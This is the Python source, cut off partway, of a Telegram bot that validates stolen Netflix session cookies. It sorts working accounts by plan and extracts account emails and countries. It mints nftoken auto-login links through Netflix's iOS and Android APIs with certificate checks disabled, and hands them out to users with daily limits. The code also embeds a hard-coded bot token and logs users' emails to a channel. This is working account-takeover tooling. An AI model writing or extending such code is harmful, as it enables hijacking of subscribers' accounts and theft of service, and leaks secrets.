#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Netflix Cookie Checker + Login Bot (pure Bot API)
- All users: check cookies, get hits TXT by plan, nftoken login links
- Admin: upload stock cookies to store, manage users
- Users: Get Login (PC/Mobile/TV) — pick plan → nftoken links OR TV code activate
- Daily link limits for users
"""

from __future__ import annotations

import sys
try:
    sys.stdout.reconfigure(line_buffering=True)
    sys.stderr.reconfigure(line_buffering=True)
except Exception:
    pass

import os
import re
import io
import json
import time
import zipfile
import hashlib
import logging
import threading
import urllib.parse
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime, date
from threading import Lock
from typing import Dict, List, Optional, Tuple, Any

import requests
from requests.exceptions import RequestException, ConnectionError
from http.client import RemoteDisconnected
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ═══════════════════ CONFIG ═══════════════════
# Railway / host env (prefer explicit vars, fallback to baked defaults)
BOT_TOKEN = (
    os.environ.get("NETFLIX_CHECKER_BOT_TOKEN")
    or os.environ.get("BOT_TOKEN")
    or os.environ.get("TELEGRAM_BOT_TOKEN")
    or "8989584440:AAHo2QSY5iz2Q5wFnRh_Gs-5XPhI8JNzHcc"
)
ADMIN_IDS = [
    int(x)
    for x in os.environ.get("ADMIN_IDS", "7734153365,8650663283,8406082965").split(",")
    if x.strip().isdigit()
]
MAX_THREADS = int(os.environ.get("MAX_THREADS", "15"))
MAX_RETRIES = 3
REQUEST_TIMEOUT = 18
DAILY_LINK_LIMIT = int(os.environ.get("DAILY_LINK_LIMIT", "5"))  # per user
API = f"https://api.telegram.org/bot{BOT_TOKEN}"

DATA_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), "nfc_bot_data")
os.makedirs(DATA_DIR, exist_ok=True)
STORE_FILE = os.path.join(DATA_DIR, "cookie_store.json")
USAGE_FILE = os.path.join(DATA_DIR, "usage.json")
PENDING_FILE = os.path.join(DATA_DIR, "pending.json")
BANS_FILE = os.path.join(DATA_DIR, "bans.json")
USERS_FILE = os.path.join(DATA_DIR, "users.json")
PRIME_STORE_FILE = os.path.join(DATA_DIR, "prime_store.json")
PROFILES_FILE = os.path.join(DATA_DIR, "profiles.json")
REFERRALS_FILE = os.path.join(DATA_DIR, "referrals.json")
PROOF_CHANNEL ="PROOF_CHANNEL", "@LOGGERSSSSS"
PROOF_TIMEOUT_SEC ="PROOF_TIMEOUT_SEC", str(15 * 60)
BAN_DAYS ="BAN_DAYS", "2"
DEV_LINK ="DEV_LINK", "https://t.me/ragebaiterss"
BOT_USERNAME ="BOT_USERNAME", "@FLIX_ACTIVATIOR_BOT"

# ── Logger channel (image-style log card sent here on every get/check/tv) ──
LOG_CHANNEL = os.environ.get("LOG_CHANNEL", "@LOGGERSSSSS")   # e.g. "@nf_feedback_logs" or "-100123456"

# ── Force join channels (Crunchyroll style inline gate) ─────────────────────
# Each entry: {"name": "display", "join": "https://t.me/...", "check": "@username_or_id"}
# Set check="" for private channels (membership won't be verified, just shown)
# ── Force-join channels (hardcoded) ─────────────────────────────────────────
# Add as many entries as needed.
# "join"  — invite link shown on the Join button (required for all channels)
# "check" — @username or -100… numeric ID used to verify membership via getChatMember
#            Leave check="" for PRIVATE channels — bot cannot verify membership,
#            so the join button is shown but the user is not blocked.
REQUIRED_CHANNELS: list = [
    # PUBLIC channel example (membership is verified):
     {"name": "➥NF LOGS", "join": "https://t.me/LOGGERSSSSS", "check": "@LOGGERSSSSS"},
    #
    # PRIVATE channel example (join button shown, not blocked if not member):
     {"name": "➥VIP Lounge", "join": "https://t.me/+a7AO65-JtOljNWU1", "check": "-1003817403496"},
     {"name": "➥NF LOGS", "join": "https://t.me/+VB6i8aT_Puc5Mzhk", "check": "-1004343585125"},
]

# ── Premium config (no referral system) ────────────────────────────────────
PREMIUM_CHECKS = int(os.environ.get("PREMIUM_CHECKS", "500"))
DEFAULT_CHECKS = int(os.environ.get("DEFAULT_CHECKS", "999999"))  # effectively unlimited for free users

UA_WEB = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
)
UA_ANDROID = "com.netflix.mediaclient/63884 (Linux; U; Android 13)"

logging.basicConfig(format="%(asctime)s | %(levelname)s | %(message)s", level=logging.INFO)
log = logging.getLogger("nfc_bot")

_session = requests.Session()
_file_lock = Lock()
user_jobs: Dict[int, dict] = {}
_check_usernames: Dict[int, str] = {}   # user_id -> username for logger


# ─────────────────────────────────────────────────────────────────────────────
# LOGGER  — sends a card to LOG_CHANNEL exactly like the image
# 🎬 Netflix Feedback
# 👤 User: @username
# 🪪 ID: 123456
# 📋 Command: get
# 📧 Email: x@gmail.com
# 📦 Plan: premium
# 🕐 Timestamp: 2026-10-30T02:50:20
# ─────────────────────────────────────────────────────────────────────────────
def log_action(username: str, user_id: int, command: str,
               email: str = "", plan: str = "", extra: str = ""):
    if not LOG_CHANNEL:
        return
    uname = f"@{username}" if username else f"<code>{user_id}</code>"
    ts = datetime.utcnow().strftime("%Y-%m-%dT%H:%M:%S")
    lines = [
        "🎬 <b>Netflix Feedback</b>",
        "──────────────────",
        f"👤 <b>User:</b> {uname}",
        f"🪪 <b>ID:</b> <code>{user_id}</code>",
        f"📋 <b>Command:</b> {command}",
    ]
    if email:
        lines.append(f"📧 <b>Email:</b> <code>{email}</code>")
    if plan:
        lines.append(f"📦 <b>Plan:</b> {plan}")
    if extra:
        lines.append(f"📝 <b>Note:</b> {extra}")
    lines.append(f"🕐 <b>Timestamp:</b> <code>{ts}</code>")
    try:
        api("sendMessage", {
            "chat_id": LOG_CHANNEL,
            "text": "\n".join(lines),
            "parse_mode": "HTML",
            "disable_web_page_preview": True,
        })
    except Exception:
        pass


# ─────────────────────────────────────────────────────────────────────────────
# FORCE JOIN GATE  — Crunchyroll-style inline keyboard
# ─────────────────────────────────────────────────────────────────────────────
def join_gate_kb():
    """Inline keyboard: one join button per channel + a ✅ Joined check button."""
    rows = []
    for ch in REQUIRED_CHANNELS:
        rows.append([{"text": f"➕ Join {ch['name']}", "url": ch["join"]}])
    rows.append([{"text": "✅ I Joined — Verify", "callback_data": "fj_verify"}])
    return {"inline_keyboard": rows}


def check_force_join(user_id: int) -> list:
    """Return list of channels the user has NOT joined yet. Empty = all joined."""
    if not REQUIRED_CHANNELS:
        return []
    missing = []
    for ch in REQUIRED_CHANNELS:
        check = ch.get("check", "")
        if not check:
            continue   # private channel — skip verification
        try:
            j = api("getChatMember", {"chat_id": check, "user_id": user_id})
            status = j.get("result", {}).get("status", "")
            if status not in ("member", "administrator", "creator"):
                missing.append(ch)
        except Exception:
            missing.append(ch)
    return missing
jobs_lock = Lock()
live_hits: Dict[int, List[dict]] = {}
hits_lock = Lock()
# user_id -> waiting state: None | "tv_code" | "admin_upload"
pending_state: Dict[int, dict] = {}
state_lock = Lock()


# ═══════════════════ STORAGE ═══════════════════
def _load(path, default):
    with _file_lock:
        if not os.path.exists(path):
            return default
        try:
            with open(path, "r", encoding="utf-8") as f:
                return json.load(f)
        except Exception:
            return default


def _save(path, data):
    with _file_lock:
        tmp = path + ".tmp"
        with open(tmp, "w", encoding="utf-8") as f:
            json.dump(data, f, indent=2, ensure_ascii=False)
        os.replace(tmp, path)


def load_store() -> dict:
    data = _load(STORE_FILE, {"premium": [], "standard": [], "basic": [], "mobile": [], "other": []})
    for k in ("premium", "standard", "basic", "mobile", "other"):
        data.setdefault(k, [])
    return data


def save_store(data):
    _save(STORE_FILE, data)


def load_usage() -> dict:
    return _load(USAGE_FILE, {})


def save_usage(data):
    _save(USAGE_FILE, data)




def load_bans() -> dict:
    return _load(BANS_FILE, {})


def save_bans(data):
    _save(BANS_FILE, data)


def is_banned(uid: int) -> tuple:
    bans = load_bans()
    rec = bans.get(str(uid))
    if not rec:
        return False, ""
    until = float(rec.get("until") or 0)
    if until and time.time() > until:
        bans.pop(str(uid), None)
        save_bans(bans)
        return False, ""
    reason = rec.get("reason") or "banned"
    left = max(0, int(until - time.time())) if until else 0
    hours = left // 3600
    return True, f"{reason} ({hours}h left)" if until else reason


def ban_user(uid: int, days: int = BAN_DAYS, reason: str = "no proof screenshot"):
    bans = load_bans()
    bans[str(uid)] = {
        "until": time.time() + days * 86400,
        "reason": reason,
        "at": datetime.utcnow().isoformat() + "Z",
    }
    save_bans(bans)


def unban_user(uid: int):
    bans = load_bans()
    bans.pop(str(uid), None)
    save_bans(bans)


def track_user(uid: int, username: str = "", full_name: str = ""):
    users = _load(USERS_FILE, {})
    key = str(uid)
    rec = users.get(key) or {}
    rec["id"] = uid
    if username:
        rec["username"] = username
    if full_name:
        rec["name"] = full_name
    rec["last_seen"] = datetime.utcnow().isoformat() + "Z"
    users[key] = rec
    _save(USERS_FILE, users)


def all_user_ids() -> list:
    users = _load(USERS_FILE, {})
    out = []
    for k, v in users.items():
        try:
            out.append(int(v.get("id") or k))
        except Exception:
            pass
    return out



def load_prime_store() -> list:
    return _load(PRIME_STORE_FILE, [])


def save_prime_store(data):
    _save(PRIME_STORE_FILE, data)


# ── Profiles (NF BOT style user stats) ──────────────────────────────────────
def load_profiles() -> dict:
    return _load(PROFILES_FILE, {})


def save_profiles(data):
    _save(PROFILES_FILE, data)


def get_profile(uid: int) -> dict:
    profiles = load_profiles()
    key = str(uid)
    if key not in profiles:
        profiles[key] = {
            "uid": uid,
            "checks": DEFAULT_CHECKS,
            "premium": False,
            "pending_refs": 0,
            "referrals": 0,
            "joined": datetime.utcnow().isoformat() + "Z",
            "referred_by": None,
        }
        save_profiles(profiles)
    return profiles[key]


def save_profile(uid: int, prof: dict):
    profiles = load_profiles()
    profiles[str(uid)] = prof
    save_profiles(profiles)


def deduct_check(uid: int, amount: int = 1) -> bool:
    """Returns True if deduction succeeded, False if out of checks."""
    prof = get_profile(uid)
    if is_admin(uid):
        return True
    if prof.get("premium"):
        return True  # premium = unlimited
    if prof.get("checks", 0) < amount:
        return False
    prof["checks"] = max(0, prof.get("checks", 0) - amount)
    save_profile(uid, prof)
    return True


def add_checks(uid: int, amount: int):
    prof = get_profile(uid)
    prof["checks"] = prof.get("checks", 0) + amount
    save_profile(uid, prof)


def set_premium(uid: int, on: bool):
    prof = get_profile(uid)
    prof["premium"] = on
    if on:
        prof["checks"] = PREMIUM_CHECKS
    save_profile(uid, prof)


# ── Referrals ────────────────────────────────────────────────────────────────
def load_referrals() -> dict:
    return _load(REFERRALS_FILE, {})


def save_referrals(data):
    _save(REFERRALS_FILE, data)


def process_referral(new_uid: int, referrer_uid: int):
    """Credit referrer when new_uid joins via their link. One-time only."""
    if new_uid == referrer_uid:
        return False
    refs = load_referrals()
    if str(new_uid) in refs:
        return False  # already processed
    refs[str(new_uid)] = referrer_uid
    save_referrals(refs)
    # mark pending on referrer until new user actually uses bot
    prof = get_profile(referrer_uid)
    prof["pending_refs"] = prof.get("pending_refs", 0) + 1
    save_profile(referrer_uid, prof)
    return True


def claim_referral_rewards(uid: int) -> int:
    """Convert pending refs to checks. Returns checks added."""
    prof = get_profile(uid)
    pending = prof.get("pending_refs", 0)
    if pending <= 0:
        return 0
    added = pending * REFERRAL_CHECKS
    prof["checks"] = prof.get("checks", 0) + added
    prof["referrals"] = prof.get("referrals", 0) + pending
    prof["pending_refs"] = 0
    save_profile(uid, prof)
    return added


def save_prime_store(data):
    _save(PRIME_STORE_FILE, data)


def _normalize_channel_ref(ref: str) -> list:
    """Build list of chat_id candidates to try for getChatMember."""
    refs = []
    ch = (ref or "").strip()
    if not ch:
        return refs
    if "t.me/+" in ch or ch.startswith("+"):
        return refs  # invite hash only — need numeric id
    if "t.me/" in ch:
        slug = ch.rstrip("/").split("/")[-1]
        if slug.startswith("+"):
            return refs
        ch = slug
    if ch.lstrip("-").isdigit():
        refs.append(int(ch))
        return refs
    uname = ch if ch.startswith("@") else f"@{ch}"
    refs.append(uname)
    # resolve to numeric
    j = api("getChat", {"chat_id": uname})
    if j.get("ok"):
        cid = (j.get("result") or {}).get("id")
        if cid is not None:
            refs.insert(0, int(cid))
    return refs


def resolve_chat_id(channel: str):
    cands = _normalize_channel_ref(channel)
    if not cands:
        ch = (channel or "").strip()
        if "t.me/+" in ch or "/+" in ch:
            return None, "private invite — add -100 channel id (bot admin required)"
        return None, "empty/invalid channel"
    # prefer numeric
    for c in cands:
        if isinstance(c, int):
            return c, ""
    return cands[0], ""


def check_user_in_channel(uid: int, channel: str) -> tuple:
    """Returns (is_member: bool, detail: str). Tries all id forms."""
    cands = _normalize_channel_ref(channel)
    if not cands:
        ch = (channel or "")
        if "t.me/+" in ch or "+" in ch:
            return False, "private invite link only — admin must add -100… id"
        return False, "invalid channel ref"
    last_err = "unknown"
    for chat_id in cands:
        j = api("getChatMember", {"chat_id": chat_id, "user_id": uid})
        if not j.get("ok"):
            last_err = str(j.get("description") or "getChatMember failed")
            # try next candidate
            continue
        status = (j.get("result") or {}).get("status") or ""
        if status in ("member", "administrator", "creator", "restricted"):
            return True, status
        if status in ("left", "kicked", "chat member not found"):
            return False, "not joined yet"
        return False, status or "not joined"
    # bot often not admin → Chat not found / not enough rights
    low = last_err.lower()
    if "not enough rights" in low or "admin" in low:
        return False, "bot needs admin rights in channel"
    if "chat not found" in low or "username" in low:
        return False, f"channel not found — bot must be in channel: {last_err}"
    return False, last_err


def check_channel_entry(uid: int, ch: dict) -> tuple:
    """Try id, username, link fields on stored channel entry."""
    tried = []
    for key in ("id", "username", "link"):
        val = ch.get(key)
        if not val:
            continue
        s = str(val).strip()
        if s in tried:
            continue
        tried.append(s)
        ok, detail = check_user_in_channel(uid, s)
        if ok:
            return True, detail
        last = detail
    return False, last if tried else "no channel id stored"



def send_photo_bytes(chat_id, photo_bytes, caption="", reply_markup=None):
    data = {"chat_id": str(chat_id), "caption": (caption or "")[:1020], "parse_mode": "HTML"}
    if reply_markup:
        data["reply_markup"] = json.dumps(reply_markup)
    return api("sendPhoto", data, files={"photo": ("proof.jpg", photo_bytes)}, timeout=60)


def schedule_proof_timeout(uid: int, chat_id: int, kind: str, meta: dict):
    """After PROOF_TIMEOUT_SEC, ban if proof not received."""
    def _watch():
        time.sleep(PROOF_TIMEOUT_SEC)
        with state_lock:
            st = pending_state.get(uid) or {}
            if st.get("mode") != "await_proof":
                return
            if st.get("proof_kind") != kind:
                return
            # still waiting
            pending_state.pop(uid, None)
        ban_user(uid, BAN_DAYS, f"no {kind} proof in 15m")
        send_message(
            chat_id,
            f"🚫 <b>BANNED — {BAN_DAYS} DAYS</b>\n"
            f"<blockquote>⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛</blockquote>\n"
            f"❌ No screenshot proof received within 15 minutes after <b>{kind}</b>\n"
            f"<blockquote>You will be able to use the bot again after {BAN_DAYS} days</blockquote>",
        )
    threading.Thread(target=_watch, daemon=True).start()


def request_proof(chat_id: int, uid: int, kind: str, meta: dict):
    with state_lock:
        pending_state[uid] = {
            "mode": "await_proof",
            "proof_kind": kind,
            "meta": meta,
            "started": time.time(),
        }
    send_message(
        chat_id,
        "📸 <b>PROOF REQUIRED</b>\n"
        "<blockquote>⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛</blockquote>\n"
        f"📷 Send a screenshot proving you used the <b>{kind}</b>\n"
        f"⏳ You have <b>15 minutes</b> to send it\n"
        f"<blockquote>⚠️ Failure to send proof = automatic <b>{BAN_DAYS}-day ban</b></blockquote>",
    )
    schedule_proof_timeout(uid, chat_id, kind, meta)


def forward_proof_to_channel(uid: int, username: str, name: str, photo_bytes: bytes, meta: dict, kind: str):
    email = meta.get("email") or "—"
    plan = meta.get("plan") or "—"
    country = meta.get("country") or "—"
    expires = meta.get("expires") or "~2 hours (nftoken)" if kind.startswith("netflix") else "session"
    caption = (
        f"🧾 <b>proof · {kind}</b>\n"
        f"────────────────\n"
        f"user: <code>{uid}</code> @{username or '—'}\n"
        f"name: {name or '—'}\n"
        f"email: <code>{email}</code>\n"
        f"plan: <b>{plan}</b>\n"
        f"country: <code>{country}</code>\n"
        f"expiry: {expires}\n"
        f"────────────────"
    )
    # try channel username / id
    ch = PROOF_CHANNEL
    send_photo_bytes(ch, photo_bytes, caption=caption)
    # also try numeric if @ fails silently — api returns ok false

def user_daily_count(uid: int) -> int:
    usage = load_usage()
    key = str(uid)
    today = date.today().isoformat()
    u = usage.get(key) or {}
    if u.get("day") != today:
        return 0
    return int(u.get("count", 0))


def inc_user_daily(uid: int) -> int:
    usage = load_usage()
    key = str(uid)
    today = date.today().isoformat()
    u = usage.get(key) or {}
    if u.get("day") != today:
        u = {"day": today, "count": 0}
    u["count"] = int(u.get("count", 0)) + 1
    usage[key] = u
    save_usage(usage)
    return u["count"]


def is_admin(uid: int) -> bool:
    return uid in ADMIN_IDS


# ═══════════════════ TELEGRAM ═══════════════════
def api(method, data=None, files=None, timeout=60):
    try:
        if files:
            r = _session.post(f"{API}/{method}", data=data or {}, files=files, timeout=timeout)
        else:
            r = _session.post(f"{API}/{method}", json=data or {}, timeout=timeout)
        return r.json()
    except Exception as e:
        log.error("API %s: %s", method, e)
        return {"ok": False}


def send_message(chat_id, text, reply_markup=None, parse_mode="HTML"):
    payload = {"chat_id": chat_id, "text": text[:4090], "parse_mode": parse_mode, "disable_web_page_preview": True}
    if reply_markup:
        payload["reply_markup"] = reply_markup
    j = api("sendMessage", payload)
    return j["result"]["message_id"] if j.get("ok") else None


def edit_message(chat_id, message_id, text, reply_markup=None):
    payload = {
        "chat_id": chat_id, "message_id": message_id, "text": text[:4090],
        "parse_mode": "HTML", "disable_web_page_preview": True,
    }
    if reply_markup:
        payload["reply_markup"] = reply_markup
    return bool(api("editMessageText", payload).get("ok"))


def delete_message(chat_id, message_id):
    api("deleteMessage", {"chat_id": chat_id, "message_id": message_id})


def answer_callback(cq_id, text=""):
    api("answerCallbackQuery", {"callback_query_id": cq_id, "text": text[:200]})


def send_document(chat_id, file_bytes, filename, caption="", reply_markup=None):
    data = {"chat_id": str(chat_id), "caption": caption[:1020], "parse_mode": "HTML"}
    if reply_markup:
        data["reply_markup"] = json.dumps(reply_markup)
    api("sendDocument", data, files={"document": (filename, file_bytes)}, timeout=120)


def download_file(file_id):
    j = api("getFile", {"file_id": file_id})
    if not j.get("ok"):
        return None
    path = j["result"].get("file_path")
    if not path:
        return None
    try:
        r = _session.get(f"https://api.telegram.org/file/bot{BOT_TOKEN}/{path}", timeout=120)
        r.raise_for_status()
        return r.content
    except Exception:
        return None


def kb(rows):
    return {"inline_keyboard": rows}


def btn(text, data):
    return {"text": text, "callback_data": data}


def reply_kb(rows, resize=True, one_time=False):
    return {"keyboard": rows, "resize_keyboard": resize, "one_time_keyboard": one_time}


def remove_kb():
    return {"remove_keyboard": True}


# ═══════════════════ COOKIE / CHECK ═══════════════════
def _djs(s):
    if not s:
        return s
    s = re.sub(r"\\x([0-9A-Fa-f]{2})", lambda m: chr(int(m.group(1), 16)), s)
    s = re.sub(r"\\u([0-9A-Fa-f]{4})", lambda m: chr(int(m.group(1), 16)), s)
    return s


def _rx(pattern, text, default=""):
    m = re.search(pattern, text)
    return m.group(1) if m else default


def netscape_to_list(content: str) -> list:
    cookies = []
    for line in content.splitlines():
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        fields = line.split("\t")
        if len(fields) >= 7:
            cookies.append({
                "domain": fields[0].replace("www", ""), "path": fields[2],
                "secure": fields[3].upper() == "TRUE", "expiration": fields[4],
                "name": fields[5], "value": fields[6],
            })
    return cookies


def parse_cookie_file(raw: bytes, filename: str = "") -> Optional[list]:
    """Robust extractor: json list, netscape, header string, mixed blocks."""
    try:
        text = raw.decode("utf-8", errors="ignore").strip()
        if not text:
            return None
        # JSON array / object
        try:
            data = json.loads(text)
            if isinstance(data, list):
                out = [c for c in data if isinstance(c, dict) and "name" in c and "value" in c]
                if out:
                    return out
            if isinstance(data, dict):
                if "name" in data and "value" in data:
                    return [data]
                # { "NetflixId": "...", "SecureNetflixId": "..." }
                if any(k in data for k in ("NetflixId", "SecureNetflixId")):
                    cookies = []
                    for k, v in data.items():
                        if isinstance(v, (str, int, float)):
                            cookies.append({"domain": ".netflix.com", "path": "/", "name": str(k), "value": str(v), "secure": True})
                    if cookies:
                        return cookies
        except json.JSONDecodeError:
            pass

        # Netscape multi-block
        if "\t" in text:
            blocks = re.split(r"\n\s*\n+", text)
            all_c = []
            for block in blocks:
                c = netscape_to_list(block)
                if c:
                    all_c.extend(c)
            if all_c:
                # if multiple independent cookie sets in one file, caller may split;
                # return combined if single set markers
                names = {c["name"] for c in all_c}
                if "NetflixId" in names or "SecureNetflixId" in names:
                    return all_c
            c = netscape_to_list(text)
            if c:
                return c

        # Header / export style
        if "NetflixId=" in text or "SecureNetflixId=" in text or "NetflixId :" in text:
            cookies = []
            # key=value pairs separated by ; or newlines
            cleaned = text.replace("NetflixId :", "NetflixId=").replace("SecureNetflixId :", "SecureNetflixId=")
            for part in re.split(r"[;\n]", cleaned):
                part = part.strip().strip(",")
                if "=" in part:
                    k, _, v = part.partition("=")
                    k, v = k.strip().strip('"'), v.strip().strip('"').strip(",")
                    if k and v and not k.startswith("#") and len(k) < 80:
                        cookies.append({"domain": ".netflix.com", "path": "/", "name": k, "value": v, "secure": True})
            if any(c["name"] in ("NetflixId", "SecureNetflixId") for c in cookies):
                return cookies

        # EditThisCookie / browser export lines without tabs
        if "netflix.com" in text.lower() and "\t" not in text:
            cookies = []
            for m in re.finditer(r'(NetflixId|SecureNetflixId|nfvdid|NetflixIdSecure)\s*[=:]\s*([^\s;,"]+)', text, re.I):
                cookies.append({"domain": ".netflix.com", "path": "/", "name": m.group(1), "value": m.group(2), "secure": True})
            if cookies:
                return cookies
        return None
    except Exception:
        return None



def cookies_to_dict(cookies: list) -> dict:
    return {str(c["name"]): str(c["value"]) for c in cookies if isinstance(c, dict) and "name" in c and "value" in c}


def cookies_to_header(cookies: list) -> str:
    return "; ".join(f"{c['name']}={c['value']}" for c in cookies if isinstance(c, dict) and "name" in c)


def cookie_fingerprint(cookies: list) -> str:
    parts = []
    for c in cookies:
        if isinstance(c, dict) and "name" in c and "value" in c:
            parts.append(f"{c['name']}={c['value']}")
    return hashlib.sha256("\n".join(sorted(parts)).encode()).hexdigest() if parts else ""


def normalize_plan(plan: str) -> str:
    p = (plan or "").lower()
    if "premium" in p:
        return "premium"
    if "standard" in p and "ads" in p:
        return "standard"
    if "standard" in p:
        return "standard"
    if "basic" in p:
        return "basic"
    if "mobile" in p:
        return "mobile"
    return "other"



# ── nftoken (ios FTL + android graphql — proven generator) ──
_IOS_API = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"
_IOS_PARAMS = {
    "appVersion": "15.48.1",
    "config": (
        '{"gamesInTrailersEnabled":"false","isTrailersEvidenceEnabled":"false",'
        '"cdsMyListSortEnabled":"true","kidsBillboardEnabled":"true",'
        '"billboardEnabled":"true","sharksEnabled":"true",'
        '"useCDSGalleryEnabled":"true","avifFormatEnabled":"false"}'
    ),
    "device_type": "NFAPPL-02-",
    "esn": "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "idiom": "phone",
    "iosVersion": "15.8.5",
    "isTablet": "false",
    "languages": "en-US",
    "locale": "en-US",
    "maxDeviceWidth": "375",
    "model": "saget",
    "modelType": "IPHONE8-1",
    "odpAware": "true",
    "path": '["account","token","default"]',
    "pathFormat": "graph",
    "pixelDensity": "2.0",
    "progressive": "false",
    "responseFormat": "json",
}
_IOS_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.request.attempt": "1",
    "x-netflix.request.client.user.guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.context.profile-guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
    "x-netflix.context.app-version": "15.48.1",
    "x-netflix.argo.translated": "true",
    "x-netflix.context.form-factor": "phone",
    "x-netflix.context.sdk-version": "2012.4",
    "x-netflix.client.appversion": "15.48.1",
    "x-netflix.context.max-device-width": "375",
    "x-netflix.context.ab-tests": "",
    "x-netflix.client.type": "argo",
    "x-netflix.client.ftl.esn": "NFAPPL-02-IPHONE8=1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "x-netflix.context.locales": "en-US",
    "accept-language": "en-US;q=1",
    "x-netflix.context.os-version": "15.8.5",
    "x-netflix.context.ui-flavor": "argo",
    "x-netflix.context.pixel-density": "2.0",
}


def _cookie_header_from_ids(netflix_id: str, secure_id: str | None = None, extra: dict | None = None) -> str:
    parts = [f"NetflixId={netflix_id}"]
    if secure_id:
        parts.append(f"SecureNetflixId={secure_id}")
    if extra:
        for k in ("nfvdid", "SecureNetflixId", "NetflixId"):
            if k in extra and extra[k] and k not in ("NetflixId", "SecureNetflixId"):
                parts.append(f"{k}={extra[k]}")
            elif k == "SecureNetflixId" and extra.get(k) and not secure_id:
                parts.append(f"{k}={extra[k]}")
    return "; ".join(parts)


def generate_nftoken(
    netflix_id_raw,
    timeout=20,
    secure_id: str | None = None,
    extra_cookies: dict | None = None,
) -> Optional[str]:
    """Generate auto-login token. Returns RAW token string (do not pre-encode)."""
    if not netflix_id_raw:
        return None
    netflix_id = urllib.parse.unquote(str(netflix_id_raw))
    secure = urllib.parse.unquote(str(secure_id)) if secure_id else None
    if extra_cookies and not secure:
        secure = extra_cookies.get("SecureNetflixId")
        if secure:
            secure = urllib.parse.unquote(str(secure))

    cookie_hdr = _cookie_header_from_ids(netflix_id, secure, extra_cookies)

    # Method 1: iOS FTL path account.token.default (most reliable)
    try:
        headers = dict(_IOS_HEADERS)
        headers["Cookie"] = cookie_hdr
        r = requests.get(
            _IOS_API,
            params=_IOS_PARAMS,
            headers=headers,
            timeout=timeout,
            verify=False,
        )
        if r.status_code == 200:
            data = r.json()
            token_data = (
                (((data.get("value") or {}).get("account") or {}).get("token") or {}).get("default")
                or {}
            )
            tok = token_data.get("token")
            if tok:
                return str(tok)
    except Exception as e:
        log.debug("ios nftoken fail: %s", e)

    # Method 2: Android CreateAutoLoginToken graphql
    try:
        payload = {
            "operationName": "CreateAutoLoginToken",
            "variables": {"scope": "WEBVIEW_MOBILE_STREAMING"},
            "extensions": {
                "persistedQuery": {
                    "version": 102,
                    "id": "76e97129-f4b5-41a0-a73c-12e674896849",
                }
            },
        }
        r2 = requests.post(
            "https://android13.prod.ftl.netflix.com/graphql",
            json=payload,
            headers={
                "User-Agent": UA_ANDROID,
                "Accept": "application/json",
                "Content-Type": "application/json",
                "Cookie": cookie_hdr,
            },
            timeout=timeout,
            verify=False,
        )
        if r2.status_code == 200:
            d = r2.json()
            tok = (d.get("data") or {}).get("createAutoLoginToken")
            if tok:
                return str(tok)
    except Exception as e:
        log.debug("android nftoken fail: %s", e)

    return None


def build_nftoken_links(tok: str) -> dict:
    """Build login URLs. Token is placed RAW in query (Netflix accepts + and / unencoded).
    Double-encoding breaks tokens and redirects to /login.
    """
    raw = str(tok).strip()
    # Minimal encode: only characters that break URLs
    safe = urllib.parse.quote(raw, safe="+/=-_.*")
    web_pc = f"https://netflix.com/?nftoken={safe}"
    web_mobile = f"https://netflix.com/unsupported?nftoken={safe}"
    intent = (
        "intent://netflix.com/unsupported?nftoken=" + safe
        + "#Intent;scheme=https;package=com.netflix.mediaclient;"
        + "S.browser_fallback_url=" + urllib.parse.quote(web_mobile, safe="")
        + ";end"
    )
    return {
        "pc": web_pc,
        "mobile": intent,
        "mobile_web": web_mobile,
        "tv": f"https://netflix.com/tv2?nftoken={safe}",
        "home": web_pc,
        "raw_token": raw,
    }



def check_one_cookie(cookies: list, label: str = "", need_token: bool = False) -> dict:
    result = {
        "status": "error", "plan": None, "plan_key": "other", "email": None, "country": None,
        "extra_members": False, "cookies": cookies, "label": label, "error": None,
        "name": None, "price": None, "login_pc": None, "login_mobile": None, "login_tv": None,
        "netflix_id": None, "token": None,
    }
    jar = cookies_to_dict(cookies)
    if not any(jar.get(k) for k in ("NetflixId", "SecureNetflixId")):
        result["status"] = "expired"
        result["error"] = "missing NetflixId"
        return result

    session = requests.Session()
    session.trust_env = False
    session.verify = False
    session.headers.update({
        "User-Agent": UA_WEB,
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9",
        "Accept-Encoding": "identity",
        "DNT": "1",
    })
    for k, v in jar.items():
        session.cookies.set(k, v, domain=".netflix.com", path="/")

    last_err = None
    for attempt in range(MAX_RETRIES):
        try:
            resp = session.get("https://www.netflix.com/account", timeout=REQUEST_TIMEOUT, allow_redirects=True)
            url_l = (resp.url or "").lower()
            if "login" in url_l or resp.status_code in (401, 403):
                result["status"] = "expired"
                result["error"] = "login redirect"
                return result
            html = resp.text or ""
            if '"membershipStatus":"CURRENT_MEMBER"' not in html:
                if not ("/account" in url_l and re.search(r'"emailAddress"', html)):
                    result["status"] = "expired"
                    result["error"] = "not CURRENT_MEMBER"
                    return result

            email = _djs(_rx(r'"emailAddress"\s*:\s*"([^"]+)"', html)) or "Unknown"
            country = _rx(r'"countryOfSignup"\s*:\s*"([A-Z]{2,3})"', html, "XX")
            plan = _djs(_rx(
